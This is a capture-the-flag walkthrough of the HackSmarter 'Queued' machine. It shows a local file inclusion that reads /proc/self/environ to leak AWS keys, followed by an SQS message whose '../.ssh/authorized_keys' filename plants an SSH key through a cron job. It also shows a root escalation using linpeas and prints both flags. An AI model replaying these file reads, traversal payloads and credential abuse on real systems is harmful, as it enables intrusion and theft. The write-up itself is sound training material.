---
title: Queued
platform: HackSmarter
level: Medium
env: Cloud
date: 2026-12-10
tags: [nmap, lfi, proc-self-environ, enumerate-iam, aws, awscli, sqs, cron, path-traversal, arbitrary-file-write, authorized_keys, ssh, linpeas]
---

Queued is a Medium-rated machine from HackSmarter that mixes web and cloud. The website has a local file inclusion bug, and reading `/proc/self/environ` through it leaks an AWS access key and secret key. I use `enumerate-iam` to see what the keys can do, and find I can use aws sqs to send messages to a queue. The LFI also lets me read content of `/etc/crontab`, which shows a running job called `report.sh` that processes messages from that queue. The job builds a file from a filename and contents in each message and doesn't sanitize the filename, so I use aws sqs send-message with `../.ssh/authorized_keys` as the filename and my public key as the contents. That writes my key into gregor's home directory and lets me SSH in as gregor. For root, I ran `linpeas`, which exposed the root password, which I use to switch to root.

## Recon

I started off with a simple nmap scan which found two open ports, SSH (22) and HTTP (8080).

```
┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ nmap -Pn -p- -sT --min-rate 10000 3.224.114.249
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-10 08:27 WAT
Nmap scan report for 3.224.114.249
Host is up (0.24s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 43.36 seconds

┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ nmap -Pn -p 22,8080 -sCV 3.224.114.249
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-10 08:28 WAT
Nmap scan report for 3.224.114.249
Host is up (0.26s latency).

PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 23:c8:3f:00:45:1a:9c:33:4c:05:55:98:99:80:06:4b (ECDSA)
|_  256 b0:96:b0:6e:0a:98:21:77:d5:29:a0:05:9a:49:69:2e (ED25519)
8080/tcp open  http-proxy Werkzeug/3.0.1 Python/3.12.3
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
|_http-title: Nyan CMS \xE2\x99\xA1 Home
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.1 200 OK
|     Server: Werkzeug/3.0.1 Python/3.12.3
|     Date: Thu, 10 Dec 2026 07:28:53 GMT
|
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 113.34 seconds
```

I decided to see what's running on the HTTP port and noticed it was just a simple editor called `Nyan CMS`.

<img width="1643" height="878" alt="image" src="https://github.com/user-attachments/assets/78d932fb-4e3b-4991-9d5b-7279dcef4f0d" />

I decided to explore the enter editor button to see what was waiting in front, and it is just a simple editor that takes any filename as text and saves it. I also observed a file name called `test.html`, but I will be back for that, first of all I decided to create a file to see how it works.

<img width="1679" height="957" alt="image" src="https://github.com/user-attachments/assets/984cea94-2c00-4ec5-abef-2fef85daee2b" />

I tried a simple `XSS` payload, then clicked save. Immediately I noticed that the editor endpoint now has a file parameter serving our file, which already hints at LFI.

<img width="1643" height="962" alt="image" src="https://github.com/user-attachments/assets/a3fcaaa9-b301-4f98-bcb7-69b139b438a8" />

With this I know what to try next so I see if I can access internal files and tried to get the content of `/etc/passwd`.

<img width="1578" height="959" alt="image" src="https://github.com/user-attachments/assets/67e244a7-99db-4fe5-ae00-4731ddeb25b9" />

Now that I have a confirmed local file inclusion (LFI), I tried escalating further to see which kind of files I can read. First I tried to read the user `gregor`'s private key, but I was hit with the `500 Internal Server` error. I also tried other files but got the same thing, that is when I noticed that my read access is limited.

<img width="1542" height="906" alt="image" src="https://github.com/user-attachments/assets/947dbdfd-4f96-4d65-be25-8f6aa4679dfa" />

Then I pushed further by reading the content of `/proc/self/cmdline` which gave the path to the source, but trying to read it gave file not found instead.

<img width="1516" height="950" alt="image" src="https://github.com/user-attachments/assets/00a4a04d-26e0-4be8-ba81-08297863933f" />
<img width="1547" height="973" alt="image" src="https://github.com/user-attachments/assets/01742a4e-94e3-47a9-a6d5-f9d9b5d7a6c5" />

With no further luck, I then tried reading the environment, which exposed an AWS ID and secret key, through `/proc/self/environ`.

<img width="1394" height="914" alt="image" src="https://github.com/user-attachments/assets/317a415f-9de0-4eaa-b791-e272f309eb77" />

With this I know what to try next, so I configure the credential and set up a profile, then enumerate to see what access I have with this key using `enumerate-iam`.

```
┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ cat ~/.aws/credentials
[nyan]
aws_access_key_id = AKIASK7GLPYGHWARBIYJ
aws_secret_access_key = qEtyJMXrh/S3DF*****CP
aws_session_token =

┌──(abzeesec㉿abzee-sec)-[~/queued/enumerate-iam]
└─$ python3 enumerate-iam.py --access-key AKIASK7GLPYGHWARBIYJ --secret-key qEtyJMXrh/S3DFB*****/HRPCP    2026-12-10 09:10:58,586 - 7502 - [INFO] Starting permission enumeration for access-key-id "AKIASK7GLPYGHWARBIYJ"
2026-12-10 09:11:00,178 - 7502 - [INFO] -- Account ARN : arn:aws:iam::161007500812:user/web
2026-12-10 09:11:00,179 - 7502 - [INFO] -- Account Id  : 161007500812
2026-12-10 09:11:00,179 - 7502 - [INFO] -- Account Path: user/web
2026-12-10 09:11:00,432 - 7502 - [INFO] Attempting common-service describe / list brute force.
2026-12-10 09:11:03,524 - 7502 - [ERROR] Remove cloudformation.describe_stack_events action
2026-12-10 09:11:05,664 - 7502 - [ERROR] Remove codedeploy.batch_get_deployment_targets action
2026-12-10 09:11:06,133 - 7502 - [ERROR] Remove codedeploy.get_deployment_target action
2026-12-10 09:11:07,068 - 7502 - [ERROR] Remove codedeploy.list_deployment_targets action
2026-12-10 09:11:12,228 - 7502 - [INFO] -- dynamodb.list_tables() worked!
2026-12-10 09:11:12,331 - 7502 - [INFO] -- lambda.list_event_source_mappings() worked!
2026-12-10 09:11:12,492 - 7502 - [INFO] -- dynamodb.list_backups() worked!
2026-12-10 09:11:12,605 - 7502 - [INFO] -- lambda.list_functions() worked!
2026-12-10 09:11:12,757 - 7502 - [INFO] -- dynamodb.list_global_tables() worked!
2026-12-10 09:11:12,920 - 7502 - [INFO] -- lambda.list_functions() worked!
2026-12-10 09:11:13,010 - 7502 - [INFO] -- dynamodb.describe_limits() worked!
2026-12-10 09:11:13,260 - 7502 - [INFO] -- dynamodb.describe_endpoints() worked!
2026-12-10 09:11:13,417 - 7502 - [INFO] -- lambda.list_layers() worked!
2026-12-10 09:11:13,513 - 7502 - [INFO] -- dynamodb.list_tables() worked!
2026-12-10 09:11:23,965 - 7502 - [INFO] -- sqs.list_queues() worked!
2026-12-10 09:14:31,751 - 7502 - [ERROR] Remove globalaccelerator.describe_accelerator_attributes action
```

Nice, we have some cool access to some commands. I firstly tried to see what I can do with the lambda and lambda list event source mapping, but got nothing out of them or what to use with them, then I shifted my focus on the `sqs` list because I have worked on something similar with it on HTB machine `Nimbus`. The Simple Queue Service (SQS) is AWS’s managed message queue, and with it I am able to list the queues.

```
┌──(abzeesec㉿abzee-sec)-[~/queued/enumerate-iam]
└─$ aws --profile nyan sqs list-queues                                                                                  {
    "QueueUrls": [
        "https://sqs.us-east-1.amazonaws.com/161007500812/reports"
    ]
}
```

I can get some information about the queue and see what we can do about it.

```
┌──(abzeesec㉿abzee-sec)-[~/queued/enumerate-iam]
└─$ aws --profile nyan sqs get-queue-attributes --queue-url https://sqs.us-east-1.amazonaws.com/161007500812/reports --attribute-name All
{
    "Attributes": {
        "QueueArn": "arn:aws:sqs:us-east-1:161007500812:reports",
        "ApproximateNumberOfMessages": "0",
        "ApproximateNumberOfMessagesNotVisible": "0",
        "ApproximateNumberOfMessagesDelayed": "0",
        "CreatedTimestamp": "1796887559",
        "LastModifiedTimestamp": "1796887559",
        "VisibilityTimeout": "30",
        "MaximumMessageSize": "262144",
        "MessageRetentionPeriod": "345600",
        "DelaySeconds": "0",
        "ReceiveMessageWaitTimeSeconds": "0",
        "SqsManagedSseEnabled": "true"
    }
}
```

I can further enumerate to read from the queue, but unfortunately it works but there's no message.

```
┌──(abzeesec㉿abzee-sec)-[~/queued/enumerate-iam]
└─$ aws --profile nyan sqs receive-message --queue-url https://sqs.us-east-1.amazonaws.com/161007500812/reports
        
┌──(abzeesec㉿abzee-sec)-[~/queued/enumerate-iam]
```

So I tried to write instead using the web format, which expects a filename and content for creating a file.

<img width="746" height="414" alt="image" src="https://github.com/user-attachments/assets/d99894de-f556-4514-b335-8b28ee7eb93c" />

```
┌──(abzeesec㉿abzee-sec)-[~/queued/enumerate-iam]
└─$ aws --profile nyan sqs send-message \
  --queue-url https://sqs.us-east-1.amazonaws.com/161007500812/reports \
  --message-body 'filename=../Abzee.txt.,content=Abzeewuzhere'                                                          {
    "MD5OfMessageBody": "be4e4bc059f36cbf0d5b3a7d2dda6a1f",
    "MessageId": "47fe64e4-1405-4b8b-82f7-80755420e1eb"
```

I was able to write a file, so I tried checking to access it with the LFI, but got file not found. I tried different combinations, like path traversal to write to the webroot, but nothing seemed to work. I tried different techniques, still no luck. Then I tried using the LFI to see if there is any cronjob running that we can use to chain this and have access to the server, so I tried to read the `/etc/crontab`.

<img width="1610" height="952" alt="image" src="https://github.com/user-attachments/assets/47584957-8655-45c2-a7e4-bedc89e303e6" />

So a cronjob is running as user gregor, calling a file called /opt/report.sh, that should be my gotten ticket. I will read the file to further understand what it does.

<img width="1551" height="946" alt="image" src="https://github.com/user-attachments/assets/da5c4ad8-fadc-43d6-81f3-657acb32f134" />


## Foothold

I will use the provided sqs queue url, using path traversal, to write my ssh public key into gregor's home ssh directory, then wait for 1 min for the cronjob to run and try to ssh using my private ssh key and the format, which is the same thing as I thought.

```
┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ cat ~/.ssh/id_rsa.pub
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQDSzlYQueR2Gx37GwQcTYOztUWA0zKNbOTCzbCDwVRqT/2qTJqL91oY7qVBA8FE4GS9IhO4cnOozC/YH0unSXSM8R7ebQSS6QCV3PXNyoBUf71Ae3hUv6/C/03iS1ScXLFCmWOQ6hEeCnZBra0xBYiGU9btZ9SJJQiuOn0FISM45HGZ+CIO6ksKwzSSo7D5RBSpO14tFFRoQ3kS3Byfi0owAz/OnEa/IqP+xF35w5ah+M1UwXtFBgqoaGav+qcsM7nKNHKLUILtvZ7xaCKKp0lpmw9m1Pp0oCC6DjdMvEwoDu29lINmxWnVlMNBmNMXuwMtZ6IMeHYjEF+ZdarkvcsRC9LgO2HrYzt8VET4OSwYCWWbjP8YtvIDwPlFFc9NbzlR2CZRH7y2ANaEvntk2zWUzC5OH1v74XToNSfiT/4OHmgdKQ1ZOTvd6NDiVcPWi/M2ORpNLyfq4R1B5AdZtz5RvqnRXbhLw3DbawtMpaTy9h+pC/Jzpa1qzTnwQKSbDjvmrqI07z0YpG5PteiRL2pW5+gzML49DS++boBLQPhJRIB4B5EL3CmnFqbrMOJv3B8UJF0MF4gw8nBwhS39EfBJ1jT2vnlSFzYovXmWuzEGpoisIPq2pBHf6l3gYBGcFG2CM+lFaH0q9lano6YREl9X6+eCvaEiQxP08qM34XqMaw== abzeesec@abzee-sec

┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ aws --profile nyan sqs send-message \
  --queue-url https://sqs.us-east-1.amazonaws.com/161007500812/reports \
  --message-body 'filename=../.ssh/authorized_keys,content=ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQDSzlYQueR2Gx37GwQcTYOztUWA0zKNbOTCzbCDwVRqT/2qTJqL91oY7qVBA8FE4GS9IhO4cnOozC/YH0unSXSM8R7ebQSS6QCV3PXNyoBUf71Ae3hUv6/C/03iS1ScXLFCmWOQ6hEeCnZBra0xBYiGU9btZ9SJJQiuOn0FISM45HGZ+CIO6ksKwzSSo7D5RBSpO14tFFRoQ3kS3Byfi0owAz/OnEa/IqP+xF35w5ah+M1UwXtFBgqoaGav+qcsM7nKNHKLUILtvZ7xaCKKp0lpmw9m1Pp0oCC6DjdMvEwoDu29lINmxWnVlMNBmNMXuwMtZ6IMeHYjEF+ZdarkvcsRC9LgO2HrYzt8VET4OSwYCWWbjP8YtvIDwPlFFc9NbzlR2CZRH7y2ANaEvntk2zWUzC5OH1v74XToNSfiT/4OHmgdKQ1ZOTvd6NDiVcPWi/M2ORpNLyfq4R1B5AdZtz5RvqnRXbhLw3DbawtMpaTy9h+pC/Jzpa1qzTnwQKSbDjvmrqI07z0YpG5PteiRL2pW5+gzML49DS++boBLQPhJRIB4B5EL3CmnFqbrMOJv3B8UJF0MF4gw8nBwhS39EfBJ1jT2vnlSFzYovXmWuzEGpoisIPq2pBHf6l3gYBGcFG2CM+lFaH0q9lano6YREl9X6+eCvaEiQxP08qM34XqMaw== abzeesec@abzee-sec' \
  --region us-east-1
{
    "MD5OfMessageBody": "273abff5e2a0e9de69f0e6946efcdd97",
    "MessageId": "7777e797-3a32-4c06-b91b-265e2c3a952e"
}
```

I will wait for a min and then try ssh using my ssh private key as user gregor.

```
┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ cp ~/.ssh/id_rsa .

┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ chmod 600 id_rsa

┌──(abzeesec㉿abzee-sec)-[~/queued]
└─$ ssh -i id_rsa gregor@3.224.114.249
The authenticity of host '3.224.114.249 (3.224.114.249)' can't be established.
ED25519 key fingerprint is: SHA256:YMIAThjpGWJQ6rV2pvDL1Ioixk5oXBFXEx1wQ15DBsM
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '3.224.114.249' (ED25519) to the list of known hosts.
Welcome to Ubuntu 24.04.5 LTS (GNU/Linux 7.0.0-1021-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Thu Dec 10 08:56:21 UTC 2026

  System load:  0.07               Temperature:           -273.1 C
  Usage of /:   21.7% of 10.58GB   Processes:             117
  Memory usage: 30%                Users logged in:       0
  Swap usage:   0%                 IPv4 address for ens5: 10.20.1.67

Expanded Security Maintenance for Applications is not enabled.

22 updates can be applied immediately.
22 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status



The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

gregor@ip-10-20-1-67:~$
```

In gregor's home directory I noticed that the file I created, `Abzee.txt.`, got in, and we then also have the content of `user.txt`.

```
gregor@ip-10-20-1-67:~$ ls -la
total 48
drwxr-x--- 7 gregor gregor 4096 Dec 10 08:56 .
drwxr-xr-x 4 root   root   4096 Dec 10 07:27 ..
drwx------ 3 gregor gregor 4096 Dec 10 07:28 .aws
-rw-r--r-- 1 gregor gregor  220 Mar 31  2024 .bash_logout
-rw-r--r-- 1 gregor gregor 3771 Mar 31  2024 .bashrc
drwx------ 2 gregor gregor 4096 Dec 10 08:56 .cache
-rw-r--r-- 1 gregor gregor  807 Mar 31  2024 .profile
drwx------ 2 gregor gregor 4096 Dec 10 08:56 .ssh
-rw-rw-r-- 1 gregor gregor   13 Dec 10 08:58 Abzee.txt.
drwxr-xr-x 2 gregor gregor 4096 Dec 10 07:27 reports
drwx------ 3 gregor gregor 4096 Dec 10 07:28 snap
-rw-r--r-- 1 gregor gregor   33 Dec 10 07:27 user.txt
gregor@ip-10-20-1-67:~$ cat Abzee.txt.
Abzeewuzhere
gregor@ip-10-20-1-67:~$ cat user.txt
6455efc98c9902567ebaccc61dc17124
gregor@ip-10-20-1-67:~$
```

## Privilege Escalation

I will run `linpeas` then carefully go through it. Through the process I come across the root password and the content of the root flag, which I think shouldn't be that way for a medium machine, getting the root flag without digging deep. But maybe it is the intended way, or a little mistake from the author, what do I know.

<img width="1247" height="751" alt="image" src="https://github.com/user-attachments/assets/7bc77047-8f7f-453a-bb28-f494bddb9b0b" />
<img width="1236" height="799" alt="image" src="https://github.com/user-attachments/assets/f9dad035-f29a-48af-a3c9-4a09a2ebe06f" />

I will grab the root password and change to root.

```
gregor@ip-10-20-1-67:/tmp$ su - root
Password:
root@ip-10-20-1-67:~# whoami
root
root@ip-10-20-1-67:~# cd /root
root@ip-10-20-1-67:~# ls -la
total 32
drwx------  5 root root 4096 Dec 10 07:27 .
drwxr-xr-x 22 root root 4096 Dec 10 07:26 ..
drwxr-xr-x  3 root root 4096 Dec 10 07:27 .aws
-rw-r--r--  1 root root 3106 Apr 22  2024 .bashrc
-rw-r--r--  1 root root  161 Apr 22  2024 .profile
drwx------  2 root root 4096 Dec 10 07:26 .ssh
-rw-------  1 root root   33 Dec 10 07:27 root.txt
drwx------  4 root root 4096 Dec 10 07:27 snap
root@ip-10-20-1-67:~# cat root.txt && cat /home/gregor/user.txt
f33109e01d99d64775459d1dd41d593e
6455efc98c9902567ebaccc61dc17124
root@ip-10-20-1-67:~#
```

## Flags

```
user.txt: 6455efc98c9902567ebaccc61dc17124
root.txt: f33109e01d99d64775459d1dd41d593e
```
